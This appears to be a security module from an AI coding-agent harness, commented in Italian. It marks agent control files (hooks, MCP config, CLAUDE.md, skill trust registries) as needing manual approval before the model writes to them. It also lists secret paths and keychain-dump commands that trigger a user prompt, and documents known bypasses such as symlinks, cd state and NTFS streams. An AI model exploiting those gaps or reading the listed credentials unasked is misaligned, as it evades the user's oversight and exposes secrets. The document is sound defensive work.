import { open, realpath } from 'node:fs/promises';
import { dirname, isAbsolute, join, posix, relative, resolve, sep } from 'node:path';

/*
 * ⛔⛔⛔ 30/8 — questo file portava anche `createPathPolicy()`, la fabbrica
 * che risolveva le campagne JSONL di TALOS-BANCO per la Board — RIMOSSA
 * insieme a `campaign-service.mjs`/`report-source.mjs`/`cost-reader.mjs`
 * (piano `elegant-spinning-dongarra.md`, "Board — da campagne TALOS-BANCO
 * a cruscotto sessioni"): TALOS-BANCO è uno strumento di misura esterno,
 * concettualmente estraneo al prodotto — l'intero server non deve più
 * sapere dov'è. Restano SOLO le due primitive di sicurezza generali,
 * usate da `workspace-files.mjs`/`workspace-tree.mjs` per il containment
 * dei percorsi del workspace — quelle non erano MAI state campagna-specifiche,
 * solo ospitate nello stesso file.
 */

import { existsSync as esisteSync, readdirSync as elencaSync, statSync as statSyncNativa, lstatSync as lstatSyncNativa, readlinkSync as readlinkSyncNativa, openSync as apriSync, readSync as leggiSync, closeSync as chiudiSync, fstatSync as fstatSyncNativa } from 'node:fs';
import { formaDiSegretoNelTesto } from './forme-di-segreto.mjs';
import { decodificaAnsiC as decodificaAnsiCDelNucleo } from './kernel/apici-ansi-c.mjs'; // 0.2.4, apice ANSI: un solo lettore di `$'…'`
import { reteEstranea, senzaFornitore } from './kernel/file-namespace-contract.mjs'; // riga 199 (0.2.5): la rete si riconosce dal testo
import {
  DISCO_VERO, OLTRE_IL_TETTO, SEGMENTO_CORTO, cartellaLunga, discoConMemoria, eDiRete, espandiNomiCorti, haUnSegmentoCorto, nomeLungoDelPosto,
  percorsoRealeAncheSeManca, percorsoVero, percorsoVeroAParole, puoStareSotto, radiceBloccataVera, segretoDalNomeCorto,
} from './vero-percorso.mjs'; // cura 029: i nomi corti 8.3
/* ⛔ Cura 029 (16/12/2026): il percorso vero per il confronto è quello NATIVO, coi nomi corti 8.3 espansi: il realpath JavaScript
   teneva `C:\PROGRA~2\…` e una cartella bloccata (le radici bloccate arrivano dal nativo) non si riconosceva per nome corto.
   Dove nessuna via sa dire il percorso vero si lancia l'errore, e chi chiama rifiuta (`irrisolvibile`), come prima. */
const realpathVero = (p) => percorsoVero(p, { seNonSiProva: 'errore' });
import { createHash } from 'node:crypto';
import { scrittureDelComando, soloLetture } from './kernel/scritture-della-shell.mjs'; // riga 252: dove scrive un comando, per la chiave del sì
import { homedir, hostname } from 'node:os';
import { basename as nomeBase, dirname as cartellaDi, relative as relativoA, resolve as risolvi, sep as separatore } from 'node:path';

/**
 * La home della persona, letta una volta per chiamata e SEMPRE sovrascrivibile dal chiamante
 * (`{ home }`): una prova che dipende dalla macchina su cui gira non è una prova.
 * ⛔ Se il sistema non sa dirla, si torna stringa vuota invece di lanciare: `~` e `$HOME`
 * restano allora testo qualunque — nessuna espansione, e nessuna eccezione da un modulo che
 * sta dentro un cancello di sicurezza.
 */
function homeDiSistema() {
  try { return homedir() ?? ''; } catch { return ''; }
}

/**
 * ⭐⭐⭐ 04/9 — W1-13, I FILE DI CONTROLLO DI TALOS (review 03/09). Sono i file che decidono COSA
 * l'agente può fare: hook, MCP, plugin, registro di fiducia, runtime del
 * provider, istruzioni (`CLAUDE.md`/`AGENTS.md`/`.claude/`), skill, memoria.
 * Una scrittura del modello su uno di questi non è una modifica al
 * progetto: è una modifica alle REGOLE — e va approvata a mano ANCHE in
 * Full access, anche con un permesso per-attrezzo «sempre».
 *
 * `file`: per nome, a qualunque profondità (un `CLAUDE.md` annidato è
 * letto comunque). `cartelleOvunque`: per segmento, a qualunque profondità
 * (anche FUORI dal workspace: `~/.claude/` è controllo per chiunque).
 * `cartelleAllaRadice`: solo come primo segmento sotto il workspace — un
 * progetto che si chiama `skills` non deve diventare tutto intoccabile.
 */
export const FILE_DI_CONTROLLO = Object.freeze({
  // ⛔ 06/11/2026 (decisione 310, revisione dei permessi del computer use): la scelta «Uso del computer» e i luoghi decidono se il modello
  //   può guidare lo schermo. Una scrittura del modello lì accenderebbe il computer use al riavvio senza carta: controllo come le altre.
  file: Object.freeze(['.harness-ui-hooks.json', '.harness-ui-mcp.json', '.provider-runtime.json', '.computer-use-impostazione.json', '.computer-use-luoghi.json', '.computer-use-esperienza.json', 'CLAUDE.md', 'AGENTS.md']),
  // ⛔ 14/09 (F01/F02 della review, verificato): `.mcp-trust` e `.plugin-trust` sono i registri dove vivono i consensi ai
  //   server MCP e ai plugin (session-registry.mjs), esattamente come `.hooks-trust`. Mancavano da questo elenco: senza,
  //   un attrezzo di scrittura del modello poteva scriverci dentro e AUTO-CONCEDERSI la fiducia. `ePercorsoDiControllo`
  //   risolve già il realpath, quindi la classificazione vale anche per un alias/symlink verso queste cartelle.
  // ⭐ PO-26, parte 2 (24/09/2026): `.talos/` è la cartella della configurazione del progetto (hook, MCP, plugin, skill),
  //   quindi è controllo per intero, come `.claude/`.
  // ⛔ 04/11/2026 (revisione del blocco permessi, aggiornamento 17:02 del brief 155): `.harness-ui-skills` è la cartella delle skill
  //   del progetto (`configurazione-progetto.mjs:27` la legge accanto a `.talos/skills`), quindi controllo come le altre, fuori dall'Accesso pieno.
  // ⛔ 16/12/2026 (REV-B 7, riga 117): `.agents/skills` è un posto standard delle skill e `.skill-trust` il registro delle loro
  //   impronte: controllo come `.claude`, altrimenti il modello scrive una skill nuova o la sua impronta e se la fa offrire.
  cartelleOvunque: Object.freeze(['.harness-ui-plugins', '.harness-ui-skills', '.hooks-trust', '.mcp-trust', '.plugin-trust', '.skill-trust', '.agents', '.claude', '.memory-store', '.talos']),
  // ⛔ 17/12/2026 (giudice 10:48, riga 0.2.9): `.husky` gira al prossimo commit della persona, `.vscode/tasks.json` all'apertura della
  //   cartella: stessa classe del gancio di git. Con `.idea` e `.github`, come la CLI (permission-engine.ts, PROTECTED_PROJECT_ROOTS) e
  //   Claude Code (`.husky` e `.vscode` protette in acceptEdits). Solo alla radice: un `.vscode` di un sotto-pacchetto resta libero.
  cartelleAllaRadice: Object.freeze(['skills', '.husky', '.vscode', '.idea', '.github']),
});

/**
 * ⭐ 04/11/2026 — DECISIONE 151 DELL'OWNER: LE COPIE DI LAVORO DI CLAUDE CODE SONO PROGETTO, NON REGOLE.
 * Reperto: foto dell'owner delle 16:16, sessione in Accesso pieno, carta «It wants to write a TALOS control file…» su
 * `OrcaOne/.claude/worktrees/nfc-lf/orca-rs/crates/orca-lfrfid/tests/firmware.rs`: `.claude` sta in `cartelleOvunque`, quindi
 * ogni file della copia chiedeva.
 * Fonti (04/11/2026):
 *   - code.claude.com/docs/en/worktrees: «the worktree is created under `.claude/worktrees/<name>/` at your repository root»;
 *     e l'esempio di `WorktreeCreate` che le mette in `$HOME/.claude/worktrees/$NAME` ⇒ la regola vale anche FUORI dal progetto.
 *   - code.claude.com/docs/en/permission-modes, «Protected paths»: `.claude` è protetta «with a few exceptions, such as Claude's
 *     own git worktrees under `.claude/worktrees/`» — la stessa eccezione, nello stesso punto.
 *   - Codex (clone 01/11, `codex-rs/protocol/src/permissions.rs:40-51`): `.git`, `.agents`, `.codex` protette solo come primo
 *     segmento di ogni radice scrivibile ⇒ le regole di una copia si cercano ALLA SUA RADICE, come per il progetto.
 *   - Hermes (clone 01/11, `agent/file_safety.py:251-252`): sotto la sua casa protegge sottocartelle precise, non tutto.
 * La regola: dentro `.claude/worktrees/<nome>/…` i tre segmenti `.claude`, `worktrees`, `<nome>` non contano più; il RESTO si
 * giudica come un progetto (nomi di controllo ovunque, cartelle ovunque, `skills/` alla radice della copia) e in più il `.git`
 * della copia (file `gitdir:` o cartella) resta controllo per intero (condizione 3 del Desktop: cambiarlo fa eseguire codice al
 * prossimo git della persona). Restano controllo `.claude/worktrees` stessa, ciò che le sta direttamente sotto e la cartella della
 * copia; una seconda `.claude` dentro la copia è la `.claude` della copia, quindi controllo.
 */
const COPIE_DI_LAVORO = Object.freeze({ cartella: '.claude', sotto: 'worktrees' });

/**
 * L'indice del `.claude` di `.claude/worktrees/<nome>/<qualcosa>`, il primo che si trova; -1 se il percorso non è dentro una copia.
 * ⛔ Un `<nome>` che comincia col punto (`.talos`, `.git`, `.claude`…) non è una copia: Claude Code le chiama `feature-auth`,
 *   `bright-running-fox`, `pr-1234` (doc «worktrees»), e una cartella nascosta lì sotto resta controllo come oggi.
 */
function inizioDellaCopia(segmenti) {
  for (let i = 0; i + 3 < segmenti.length; i += 1) {
    if (segmenti[i] === COPIE_DI_LAVORO.cartella && segmenti[i + 1] === COPIE_DI_LAVORO.sotto && !segmenti[i + 2].startsWith('.')) return i;
  }
  return -1;
}

/**
 * ⛔ Condizione 4 della CLI: su Windows (e sul disco di serie del Mac) `.GIT/Config` È `.git/config`. Lì il confronto si fa
 * senza maiuscole, per TUTTA la funzione: aggiunge carte, non ne toglie nessuna che oggi c'è.
 */
function confrontoPer(piattaforma, grafiaDellaShell = false) {
  /* ⛔ Cura 029 Kelvin, condizione del giudice (17/12): qui il confronto serve solo a NEGARE (carta sui file di controllo e sui ganci
     di git), quindi resta la piega più larga, `toLowerCase`: «.GIT» e «.Git» con lettere non ASCII (É = é su NTFS) chiedono come prima.
     Come Hermes `agent/file_safety.py:86-89`: casefold solo per le chiavi che negano. */
  /* ⛔ Giudice 17/12 10:26 (gemella di `PROTECTED_PROJECT_ROOTS` della CLI): Win32 toglie il punto finale di una cartella e i punti
     e gli spazi finali dell ultimo nome, quindi da cmd «echo x> .git.\hooks\pre-commit» finisce in `.git\hooks` (misurato il 17/12).
     Solo per ciò che scrive la SHELL (`grafiaDellaShell`): le scritture di Node non li tolgono («CLAUDE.md.» è un altro file,
     `.claude./x` dà ENOENT, misurato il 17/12), e per quelle niente carta su un file che non si scrive (N17 N18, decisione 375). */
  if (piattaforma === 'win32' && grafiaDellaShell) return (s) => s.toLowerCase().replace(/[. ]+$/u, '');
  if (piattaforma === 'win32') return (s) => s.toLowerCase();
  return piattaforma === 'darwin' ? (s) => s.toLowerCase() : (s) => s;
}

/**
 * ⛔ Cura 029 Kelvin (17/12/2026): si piegano SOLO le lettere A-Z. `toLowerCase` (e `path.win32.relative`, che lo usa dentro) fa
 * di K kelvin (U+212A) una k, di Å angstrom (U+212B) una å, di Ω ohm (U+2126) una ω; NTFS no: «wsK» è una cartella SORELLA di
 * «wsk», e una lettura lì sembrava dentro il progetto. Come Codex `eq_ignore_ascii_case` (codex-rs/core-plugins/src/
 * marketplace_policy.rs:581) e la CLI (`cli/src/security/evaluate.ts`).
 */
export function piegaAscii(s) {
  return String(s).replace(/[A-Z]+/gu, (m) => m.toLowerCase());
}

/**
 * True se `percorso` (relativo al workspace o assoluto) tocca un file di
 * controllo. ⛔ Confronto sul percorso REALE: `../`, symlink e junction
 * che puntano a uno di quei file non lo aggirano. Mai un'eccezione: un
 * percorso che non si riesce a risolvere torna `true` (fallisce chiuso —
 * meglio una card di troppo che una regola riscritta in silenzio).
 * ⛔ 04/11 (condizione 1 di Performance sulla 151): nessuna risoluzione in più per file — le copie si giudicano sui segmenti del
 *   percorso reale già calcolato qui.
 * ⛔ 04/11/2026, decisione 155 dell'owner: la decisione 152 (`.git/hooks`, `.git/config` e il puntatore `gitdir:` come file di
 *   controllo) è ANNULLATA e le sue righe sono tolte. In Accesso pieno questa funzione non si chiama nemmeno (il cancello del
 *   registro, `costruisciCancelloFileDiControllo`); nelle altre modalità `.git` torna libero com'era prima della 152, tranne il
 *   `.git` di una copia di lavoro (condizione 3 della 151, sotto).
 */
export function ePercorsoDiControllo(cartella, percorso, { realpathFn = realpathVero, piattaforma = process.platform } = {}) {
  if (typeof cartella !== 'string' || cartella.length === 0 || typeof percorso !== 'string' || percorso.length === 0) return false;
  let radice;
  let reale;
  try {
    radice = percorsoRealeAncheSeManca(risolvi(cartella), realpathFn, [cartella]);
    /* R1 della revisione del blocco permessi (04/11/2026): su NTFS `CLAUDE.md::$DATA` È `CLAUDE.md` (e `.claude::$INDEX_ALLOCATION`
       è la cartella `.claude`), quindi il nome dello stream si toglie PRIMA del confronto. */
    const scritto = risolvi(cartella, percorso);
    reale = percorsoRealeAncheSeManca(piattaforma === 'win32' ? senzaStreamNtfs(scritto) : scritto, realpathFn, [cartella]);
  } catch {
    return true;
  }
  const uguale = confrontoPer(piattaforma);
  const nome = uguale(nomeBase(reale));
  if (FILE_DI_CONTROLLO.file.some((f) => uguale(f) === nome)) return true;
  const ovunque = FILE_DI_CONTROLLO.cartelleOvunque.map(uguale);
  const allaRadice = FILE_DI_CONTROLLO.cartelleAllaRadice.map(uguale);
  const relativo = relativoA(radice, reale);
  const dentro = relativo !== '' && !relativo.startsWith('..') && !relativo.includes(`..${separatore}`);
  const segmenti = (dentro ? relativo : reale).split(/[\\/]+/).filter(Boolean).map(uguale);
  const cartelle = segmenti.slice(0, -1);
  const copia = inizioDellaCopia(segmenti);
  const esente = (k) => copia >= 0 && k >= copia && k <= copia + 2;
  if (cartelle.some((s, k) => !esente(k) && ovunque.includes(s))) return true;
  if (dentro && cartelle.length > 0 && allaRadice.includes(cartelle[0])) return true;
  if (copia >= 0) {
    const radiceDellaCopia = copia + 3;
    if (segmenti[radiceDellaCopia] === '.git') return true; // condizione 3 della 151: il `.git` della copia resta controllo per intero
    if (radiceDellaCopia < cartelle.length && allaRadice.includes(cartelle[radiceDellaCopia])) return true;
  }
  return false;
}

/**
 * Registro owner riga 46, decisione 7c (09/11/2026 20:14): in Accesso pieno la carta torna SOLO per i ganci e la configurazione di
 * git — una cartella `hooks` sotto un `.git`, o un file `config`/`config.worktree` dentro un `.git` (anche `.git/modules/<x>/`).
 * Fanno girare codice più tardi, al prossimo `git commit` della persona. Il resto di `.git/` resta libero (la 155).
 * Stessa risoluzione di `ePercorsoDiControllo` (percorso reale, stream NTFS, maiuscole su Windows e Mac); un percorso che non si
 * risolve torna `true` solo se nomina `.git` (fallisce chiuso senza carte in più sul resto).
 */
export function eGancioOConfigurazioneDiGit(cartella, percorso, { realpathFn = realpathVero, piattaforma = process.platform, grafiaDellaShell = false } = {}) {
  if (typeof cartella !== 'string' || cartella.length === 0 || typeof percorso !== 'string' || percorso.length === 0) return false;
  let reale;
  let scritto;
  try {
    scritto = risolvi(cartella, percorso);
    if (piattaforma === 'win32') scritto = senzaStreamNtfs(scritto);
    reale = percorsoRealeAncheSeManca(scritto, realpathFn, [cartella]);
  } catch {
    return /(^|[\\/])\.git[. ]*([\\/:]|$)/iu.test(percorso);
  }
  const uguale = confrontoPer(piattaforma, grafiaDellaShell);
  /* il file `.git` di un sottomodulo o di una copia di lavoro (`gitdir: …`) dice a git dove stanno ganci e configurazione; una cartella
     `.git` vera non si scrive come file, quindi resta com'era (nessuna carta per una scrittura che non avverrà, decisione 375) */
  if ([scritto, reale].some((p) => uguale(nomeBase(p)) === '.git')) {
    if (reteEstranea(reale, [cartella])) return true;
    try { return !statSyncNativa(reale).isDirectory(); } catch { return true; }
  }
  const segmenti = reale.split(/[\\/]+/).filter(Boolean).map(uguale);
  const git = segmenti.indexOf('.git');
  if (git < 0) return false;
  /* `.git/<x>` o, per un sottomodulo o una copia di lavoro, `.git/modules|worktrees/<nome>/<x>`: un ramo che si chiama `config` o
     `hooks` (`.git/refs/heads/config`) non è la configurazione */
  const dopo = segmenti.slice(git + 1);
  if (dopo[0] === 'modules') {
    /* il nome di un sottomodulo è di serie il suo percorso (`vendor/lib`), e i sottomoduli si annidano (`a/modules/b`): dove finisce
       il nome non si sa, quindi dopo il primo segmento del nome un `hooks` o un `config` finale contano sempre (anche
       `modules/sub/refs/heads/config`, che può essere la configurazione del sottomodulo `sub/refs/heads`) */
    const sotto = dopo.slice(2);
    return sotto.includes('hooks') || ['config', 'config.worktree', 'commondir'].includes(sotto.at(-1)) || (sotto.at(-3) === 'worktrees' && sotto.at(-1) === 'gitdir');
  }
  /* `commondir` (in ogni cartella di git) e `gitdir` di una copia di lavoro dicono a git dove stanno la cartella comune e quella della copia */
  const copia = dopo[0] === 'worktrees' && dopo.length >= 3;
  const resto = copia ? dopo.slice(2) : dopo;
  return resto[0] === 'hooks' || (resto.length === 1 && ['config', 'config.worktree', 'commondir', ...(copia ? ['gitdir'] : [])].includes(resto[0]));
}

/**
 * La 46 dal terminale (lavoro 06g): un comando della shell che scrive i ganci o la configurazione di git (anche copiando una cartella
 * dentro `.git`), o che dà a git una chiave che avvia un programma (`git config`, `git -c`, `git clone -c`). Le chiavi sono quelle di
 * `SCHEMA_CHIAVI_DA_CARTA` (kernel/git-sicuro.mjs), un solo elenco. Una scrittura illeggibile che nomina `.git` conta (chiuso).
 */
export function comandoToccaIGanciDiGit(cartella, comando, opzioni = {}) {
  if (typeof cartella !== 'string' || cartella.length === 0) return false;
  const letto = scrittureDelComando(comando, { cartella });
  if (letto.chiaviDiGit?.length) return true;
  if (letto.illeggibili.some((x) => /(^|[\\/\s])\.git[. ]*([\\/:]|$)/iu.test(String(x?.scritto ?? '')))) return true;
  return letto.bersagli.some((b) => [b.percorso, ...(b.cartella ? [join(b.percorso, 'config'), join(b.percorso, 'hooks', 'x')] : [])]
    .some((p) => eGancioOConfigurazioneDiGit(cartella, p, { ...opzioni, grafiaDellaShell: true })));
}

/**
 * R1 (04/11/2026): ogni segmento perde ciò che segue il primo `:` (il nome dello stream NTFS e il suo tipo), tranne la lettera del
 * disco in testa. Come Hermes, che rifiuta i due punti in ogni componente perché su Windows aprono uno stream alternativo
 * (`tools/skills_hub_models.py:219-222`, clone 01/11). Nessuna lettura del disco: è solo testo.
 * Esportata per il registro (374, L1 del revisore B del giro 8: il file adottato dopo una carta è quello che il kernel ha scritto).
 */
export function senzaStreamNtfs(percorso) {
  let disco = true; // la lettera del disco è il primo pezzo vero, anche dopo `\\?\` o `\\.\`
  return percorso.split(/([\\/])/u).map((pezzo) => {
    if (pezzo === '' || pezzo === '/' || pezzo === '\\' || pezzo === '?' || pezzo === '.') return pezzo;
    const tieni = disco && /^[A-Za-z]:$/u.test(pezzo);
    disco = false;
    return tieni ? pezzo : pezzo.replace(/:.*$/su, '');
  }).join('');
}

/**
 * ⛔⛔⛔⛔ F15, 17/09/2026 — LA CLASSE DEI PERCORSI SEGRETI. Owner, P0-bis corsia D:
 * «entrambi stretto». È l'INNESCO di una domanda, non un confine.
 *
 * ⛔ LA DISTINZIONE CHE TIENE IN PIEDI TUTTO IL FILE, ed è la stessa che
 * `custom-task.mjs` (28/8) dichiara nel verso opposto: una denylist usata come
 * CONFINE («questi percorsi non si toccano») è la strategia che la ricerca 2026
 * dà per fallita — gli escape documentati stanno proprio in quella categoria
 * (Docker, «AI Coding Agent Horror Stories», 18/05/2026; Pillar, «The Week of
 * Sandbox Escapes», 20/07/2026). Qui la lista NON è il confine: è l'innesco di
 * una DOMANDA alla persona. Chi la aggira (offuscando il percorso, leggendolo
 * da uno script, montandolo altrove) ottiene il comportamento di OGGI, non un
 * permesso in più: un innesco incompleto perde una domanda, un confine
 * incompleto perde una chiave. ⇒ Aggiungere una voce qui non può rompere
 * niente; toglierla non può aprire niente che oggi sia chiuso.
 *
 * ⭐ Ricerca PRIMA di scrivere (fonte + data), per la FORMA dell'elenco, non per copiarlo:
 *   - Claude Code, «Configure permissions» (code.claude.com/docs/en/permissions, letta il
 *     17/09/2026): le regole sui file si scrivono con la sintassi **gitignore**, con quattro
 *     ancoraggi distinti — `//assoluto`, `~/home`, `/relativo-alla-sorgente`, `relativo`; un
 *     nome nudo (`Read(.env)`) equivale allo stesso nome preceduto da un doppio asterisco,
 *     cioè vale a QUALUNQUE profondità; su
 *     Windows i percorsi sono normalizzati in forma POSIX prima del confronto; e una regola
 *     `!` (`Read(*.env)` poi `Read(!sample.env)`) ritaglia le eccezioni.
 *     ⇒ da qui tre scelte di questo file: (a) il confronto si fa sui SEGMENTI, non sulla
 *     stringa; (b) i separatori Windows si normalizzano PRIMA; (c) esistono le ESENZIONI
 *     (`.env.example`, `id_rsa.pub`), perché una domanda inutile addestra a cliccare sì.
 *     ⛔ Dalla stessa pagina, il vincolo che questo file eredita: le regole sui percorsi
 *     valgono per i comandi di lettura che il nome del file lo DICONO (`cat`, `head`, `sed`,
 *     e i bersagli di `>`/`<`), non per chi legge un file senza nominarlo (`grep -r` dalla
 *     cartella che lo contiene, o uno script che lo apre da solo). Stesso limite qui, ed è
 *     dichiarato: questo è un innesco, non una sandbox.
 *
 * ⛔ I LIMITI NOTI, scritti qui perché nessuno li riscopra credendoli difetti (17/09/2026, dal
 * controllo avversariale — dichiarati, non curati, perché curarli vorrebbe dire smettere di
 * essere un innesco lessicale e diventare una sandbox):
 *   - **i link simbolici non si vedono.** L'innesco guarda il TESTO del comando, non il disco:
 *     un `ln -s ~/.ssh/id_rsa ./chiave` e poi `cat ./chiave` non chiede. `ePercorsoDiControllo`
 *     qui sopra risolve il realpath perché giudica UN percorso; qui i pezzi sono molti e
 *     spesso non esistono affatto (glob, variabili, argomenti) — toccare il disco per ognuno
 *     sarebbe un costo per ogni comando e comunque non chiuderebbe il buco lessicale.
 *   - **falsi positivi plausibili e accettati**: `ls /usr/share/keyrings` (una cartella di
 *     chiavi APT pubbliche, che chiede per via del segmento `keyrings`) e un file `.key` di
 *     Keynote. Entrambi producono UNA domanda in più, mai un blocco: il prezzo dichiarato del
 *     lato conservativo su due nomi che nella stragrande maggioranza dei casi sono segreti.
 *   - **lo stato di `cd` non è modellato**: dopo un `cd ~/.ssh`, un `cat config` in un comando
 *     SUCCESSIVO non chiede — il pezzo `config` da solo non nomina niente di dichiarato, e
 *     questo modulo non sa dove la shell si trova. (Nello STESSO comando, `cd ~/.ssh && cat
 *     config` chiede, perché `~/.ssh` è lì da leggere.)
 *   - Il registro, sulla cosa da proteggere: la ricerca sulle credenziali degli agenti 2026
 *     (GitGuardian, «State of Secrets Sprawl 2026» — 24.008 segreti unici nei file di
 *     configurazione MCP pubblici, ~150 segreti per portatile di sviluppatore, e ~40% dentro
 *     le cartelle degli strumenti AI; Amazon Q, credenziali AWS vive caricate da
 *     `.amazonq/mcp.json` senza consenso) dice che il posto dove i segreti stanno DAVVERO
 *     sono le cartelle prevedibili della home e i file di ambiente — che è esattamente
 *     questa lista, e non un elenco di comandi pericolosi.
 *
 * `cartelle`: un segmento con questo nome, a QUALUNQUE profondità, rende segreto tutto ciò
 * che sta dentro (e la cartella stessa: `ls ~/.ssh` chiede). `fileInCartella`: solo quel nome
 * dentro quella cartella — `~/.docker/` contiene anche `daemon.json`, che segreto non è.
 * `nomiFile`/`prefissiNome`/`estensioni`: il nome finale, a qualunque profondità.
 * `esenzioni`: ciò che per CONVENZIONE è pubblico e non deve mai generare una domanda.
 */
export const PERCORSI_SEGRETI = Object.freeze({
  cartelle: Object.freeze(['.ssh', '.aws', '.gnupg', '.password-store', 'keyrings']),
  fileInCartella: Object.freeze({
    '.docker': Object.freeze(['config.json']),
    '.kube': Object.freeze(['config']),
  }),
  // ⛔ `.provider-runtime.json` è il file dove TALOS custodisce le chiavi dei fornitori
  //   (`provider-credential-store.mjs`, `runtimeFile`): sta già in `FILE_DI_CONTROLLO.file`
  //   qui sopra, ma quella lista guarda le SCRITTURE del modello — non `shell` né `leggi`.
  //   Le due liste dicono due cose diverse sullo stesso file, e vanno tenute entrambe.
  // ⛔ 08/10/2026 (F-S-001, «come Hermes»): `.envrc` — il file di direnv, che esporta variabili d'ambiente e quindi segreti;
  //   Hermes lo blocca in lettura con le varianti di `.env` (`agent/file_safety.py:332-334`, clone 65ad529). Qui mancava.
  /* ⛔ 09/10/2026 (stress test della 0.5.0; owner «Insieme stretto (Consigliata)»): `secrets.json` usciva nella ricerca e si leggeva
     senza domanda. Nessun concorrente ha una lista generale (Hermes protegge solo i suoi file, `agent/file_safety.py`; Claude Code
     propone `Read(./secrets/**)` e `Read(./config/credentials.json)` come regole da scrivere, docs «Settings»): qui l'insieme
     stretto e NOMI ESATTI — `secrets.*` nei quattro formati di configurazione, `.secrets`, `credentials.json` (il segreto OAuth
     di Google) — più le chiavi di account di servizio (`SERVICE_ACCOUNT` qui sotto). `secrets.example.json` e `secret_manager.py`
     restano pubblici. */
  nomiFile: Object.freeze(['.netrc', '_netrc', '.npmrc', '.pypirc', '.pgpass', '.git-credentials', '.provider-runtime.json', '.envrc',
    'secrets.json', 'secrets.yaml', 'secrets.yml', 'secrets.toml', '.secrets', 'credentials.json']),
  prefissiNome: Object.freeze(['id_rsa', 'id_ed25519', 'id_ecdsa', 'id_dsa']),
  estensioni: Object.freeze(['.pem', '.key', '.p12', '.pfx', '.jks', '.keystore', '.ppk']),
  esenzioni: Object.freeze(['.pub', '.example', '.sample', '.template', '.dist']),
  /*
   * ⛔ Le esenzioni che valgono ANCHE dentro una cartella dichiarata segreta, E anche contro il
   * CONFINE (l'unico posto in tutto il file dove un'esenzione scavalca il secondo innesco). È
   * una sola, e per una ragione precisa: `~/.ssh/id_rsa.pub` è una chiave PUBBLICA — si incolla
   * in un pannello di deploy, si stampa a schermo, ed è una delle cose che si chiedono più
   * spesso dentro `~/.ssh`. Chiedere lì insegna a rispondere sì senza leggere, e la volta che
   * conta (`id_rsa`, senza `.pub`) la persona clicca sì per abitudine.
   * ⛔ Solo per il FILE, mai per la cartella: `ls ~/.ssh` resta un segreto — elenca anche ciò
   *   che pubblico non è.
   * ⛔ Le altre quattro NON valgono dentro una cartella segreta né contro il confine:
   *   `credenziali.sample` dentro `~/.aws` è un file che qualcuno ha chiamato così, non una
   *   convenzione pubblica.
   * ⛔ 17/09: questa riga è nata INERTE sul proprio esempio — l'esenzione c'era per la classe e
   *   il confine chiedeva lo stesso. Un'esenzione che non esenta il caso che il suo commento
   *   cita non è un'esenzione: è una frase. Curata, e provata su entrambi gli inneschi.
   */
  esenzioniOvunque: Object.freeze(['.pub']),
  // Il portachiavi del sistema, nei tre sistemi operativi: si nomina per percorso…
  coppiePortachiavi: Object.freeze([['library', 'keychains'], ['microsoft', 'credentials'], ['microsoft', 'vault']]),
  // …oppure per il comando che lo apre. ⛔ Deliberatamente CORTO e non ambiguo: `security` da
  //   solo è una parola comune, quindi entra solo con il suo sottocomando vero.
  comandiPortachiavi: Object.freeze(['cmdkey', 'vaultcmd', 'secret-tool']),
  frasiPortachiavi: Object.freeze([/\bsecurity\s+(?:find-generic-password|find-internet-password|dump-keychain)\b/i]),
});

/** Le tre scritture della home, più `~`: un innesco che non le conosce non innesca quasi mai. */
function conLaHomeEspansa(grezzo, home) {
  let t = String(grezzo).trim().replace(/^["'`]+/, '').replace(/["'`]+$/, '');
  if (t === '') return '';
  if (typeof home === 'string' && home !== '') {
    t = t.replace(/^~(?=$|[\\/])/, home);
    /* ⛔ Uscita di riparazione, giro 2 (12/11/2026, revisore A, B5): su Windows la casa si scrive anche in due pezzi
       (`%HOMEDRIVE%%HOMEPATH%`), con le graffe di PowerShell (`${env:USERPROFILE}`) e col solo `%HOMEPATH%` / `$env:HOMEPATH`, che è
       la casa SENZA il disco: cmd la apre sul disco corrente, che quasi sempre è quello della casa. Si legge come la casa intera:
       una carta in più se il comando sta su un altro disco, mai una in meno. Prima le conosceva solo la lettura in Accesso pieno. */
    if (process.platform === 'win32') {
      t = t.replace(/%HOMEDRIVE%%HOMEPATH%|\$env:HOMEDRIVE\$env:HOMEPATH|\$\{env:HOMEDRIVE\}\$\{env:HOMEPATH\}/giu, () => home);
      t = t.replace(/%HOMEPATH%|\$\{env:HOMEPATH\}|\$env:HOMEPATH(?![A-Za-z0-9_])/giu, () => home);
      t = t.replace(/\$\{env:(?:USERPROFILE|HOME)\}|\$env:HOME(?![A-Za-z0-9_])/giu, () => home);
    }
    t = t.replace(/%USERPROFILE%|%HOME%|\$\{HOME\}|\$env:USERPROFILE|\$HOME(?![A-Za-z0-9_])/gi, home);
  }
  t = t.replace(/\\/g, '/');
  /* ⛔ Giro 2 (revisore A, B3): `C:\\Users\\…` e `C://Users//…`, le barre raddoppiate che un modello scrive da sé, sono lo stesso
     percorso (`path.resolve` le unisce) e non un indirizzo web: una lettera sola non è uno schema. Prima `://` le faceva saltare. */
  if (process.platform === 'win32') t = t.replace(/^([A-Za-z]):\/{2,}/u, (_, disco) => `${disco}:/`);
  /* ⛔ Giro piccolo A1 (12/11/2026, owner 22:27 «Sì, rimettila»): dietro il prefisso dello spazio dei nomi (`\\?\`, `\\.\`, `\??\`, e
     quindi anche `\\?\GLOBALROOT\…` e `\\?\UNC\…`) le barre raddoppiate si uniscono come sopra. `\\?\C:\\Users\\…\\.ssh\\id_ed25519`
     è la chiave SSH (Node e `Get-Content` la aprono), ma `C://` sembrava un indirizzo web e nessun controllo la guardava. Una carta
     in più su un file normale scritto così in «Scrive nel progetto» (la forma lunga non sta mai dentro il progetto, come la forma
     lunga semplice): voluta. Hermes guarda la stringa grezza prima di risolverla (`agent/file_safety.py:387-394`) e rifiuta solo
     `\??\`, `\\.\`, `\\?\UNC\` e `\\?\GLOBALROOT\` (`:146-162`, messaggio `:165-175`); la forma lunga semplice `\\?\C:\…` la lascia
     passare (`:135-139`) e va al percorso risolto, dove valgono i suoi controlli di sempre (`:395`). Questa riga unisce solo le barre: i controlli di qui sotto guardano il percorso. */
  if (process.platform === 'win32') t = t.replace(/^(\/\/[?.]\/|\/\?\?\/)(.*)$/su, (_, prefisso, resto) => `${prefisso}${resto.replace(/\/{2,}/gu, '/')}`);
  return t;
}

/** I segmenti veri di un percorso: via i vuoti, via `.` e `..` (che non sono nomi). */
/*
 * ⛔ K1 dello stress test della CLI 0.6.7 (16/10/2026, S1): `leggi ".env::$DATA"` leggeva il `.env` SENZA chiedere, anche in v1 —
 *   lo stream alternato di NTFS (`nome:stream`, `::$DATA`, `:Zone.Identifier`) apre lo STESSO file, ma il nome finale non era più
 *   `.env` e la classe del segreto non scattava. Il rifiuto degli ADS di `validateCandidate` non sta sulla strada della lettura.
